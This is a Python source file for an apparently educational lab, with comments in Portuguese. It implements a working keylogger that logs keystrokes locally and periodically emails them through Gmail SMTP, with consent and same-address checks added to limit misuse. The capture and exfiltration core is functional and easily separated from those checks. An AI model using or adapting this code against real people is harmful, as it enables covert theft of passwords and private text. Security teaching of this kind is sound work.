"""
Envio automatico do que foi digitado — somente para a sua propria conta.

Medidas deste laboratorio (de proposito, para nao virar ferramenta de ataque):
- nao inicia se LAB_CONSENT for diferente de SIM;
- le e-mail e senha de app só de variaveis de ambiente, nunca do codigo;
- so envia se origem e destino forem o mesmo endereco (a sua conta de teste);
- tambem grava log.txt localmente;
- ESC encerra e tenta enviar o que ainda estiver na memoria.

Crie um e-mail descartavel. Nao use a senha normal da conta: no Gmail,
ative a verificacao em duas etapas e gere uma senha de app. Apague essa
senha de app quando terminar o desafio.
"""
""""
No Linux ou macOS, troque $env:NOME="valor" por export NOME="valor".
"""

from __future__ import annotations

import os
import smtplib
import sys
from email.message import EmailMessage
from pathlib import Path
from threading import Timer

from pynput import keyboard

PASTA = Path(__file__).resolve().parent
ARQUIVO_LOG = PASTA / "log.txt"
INTERVALO = int(os.environ.get("INTERVALO_SEGUNDOS", "60"))

buffer = ""
temporizador: Timer | None = None


def registrar_local(texto: str) -> None:
    with ARQUIVO_LOG.open("a", encoding="utf-8") as arquivo:
        arquivo.write(texto)


def configurar() -> tuple[str, str, str]:
    if os.environ.get("LAB_CONSENT") != "SIM":
        raise SystemExit(
            "Envio bloqueado. Defina LAB_CONSENT=SIM somente se esta "
            "for a sua maquina e a conta de e-mail for sua."
        )
    origem = os.environ.get("EMAIL_ORIGEM", "").strip()
    destino = os.environ.get("EMAIL_DESTINO", "").strip()
    senha = os.environ.get("SENHA_APP", "").strip().replace(" ", "")
    if not origem or not destino or not senha:
        raise SystemExit(
            "Defina EMAIL_ORIGEM, EMAIL_DESTINO e SENHA_APP no ambiente. "
            "Nao coloque a senha dentro deste arquivo."
        )
    if origem.lower() != destino.lower():
        raise SystemExit(
            "Por seguranca, este laboratorio so envia e-mail para a "
            "mesma conta de origem. Use um e-mail de teste seu."
        )
    return origem, destino, senha


def enviar_email(origem: str, destino: str, senha: str) -> None:
    global buffer
    texto = buffer
    if not texto.strip():
        return
    mensagem = EmailMessage()
    mensagem["Subject"] = "[LAB DIO] Simulacao educacional de keylogger"
    mensagem["From"] = origem
    mensagem["To"] = destino
    mensagem.set_content(
        "Texto digitado de proposito durante o laboratorio da DIO.\n"
        "Apague este e-mail e a senha de app ao terminar.\n\n"
        + texto
    )
    try:
        with smtplib.SMTP("smtp.gmail.com", 587, timeout=20) as servidor:
            servidor.ehlo()
            servidor.starttls()
            servidor.login(origem, senha)
            servidor.send_message(mensagem)
        print("E-mail de laboratorio enviado para a sua propria conta.")
        buffer = ""
    except Exception as erro:  # noqa: BLE001 — o aluno precisa ver a falha de SMTP
        print(f"Falha no envio (o log local foi mantido): {erro}")


def agendar(origem: str, destino: str, senha: str) -> None:
    global temporizador

    def ciclo() -> None:
        enviar_email(origem, destino, senha)
        agendar(origem, destino, senha)

    temporizador = Timer(INTERVALO, ciclo)
    temporizador.daemon = True
    temporizador.start()


def on_press(tecla, origem: str, destino: str, senha: str):
    global buffer

    def guardar(texto: str) -> None:
        global buffer
        buffer += texto
        registrar_local(texto)

    try:
        guardar(tecla.char)
    except AttributeError:
        if tecla == keyboard.Key.space:
            guardar(" ")
        elif tecla == keyboard.Key.enter:
            guardar("\n")
        elif tecla == keyboard.Key.backspace:
            guardar("[BACKSPACE]")
        elif tecla == keyboard.Key.tab:
            guardar("\t")
    if tecla == keyboard.Key.esc:
        guardar("\n--- envio encerrado (ESC) ---\n")
        if temporizador is not None:
            temporizador.cancel()
        enviar_email(origem, destino, senha)
        print("Captura encerrada.")
        return False
    return None


def main() -> None:
    origem, destino, senha = configurar()
    print("LABORATORIO EDUCACIONAL — envio apenas para a propria conta")
    print(f"Destino: {destino}")
    print(f"Intervalo: {INTERVALO}s. ESC encerra e envia o restante.")
    print("Digite somente texto de teste. Nao digite senhas reais.")
    registrar_local("\n--- nova captura com envio para a propria conta ---\n")
    agendar(origem, destino, senha)
    with keyboard.Listener(
        on_press=lambda tecla: on_press(tecla, origem, destino, senha)
    ) as listener:
        listener.join()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(0)
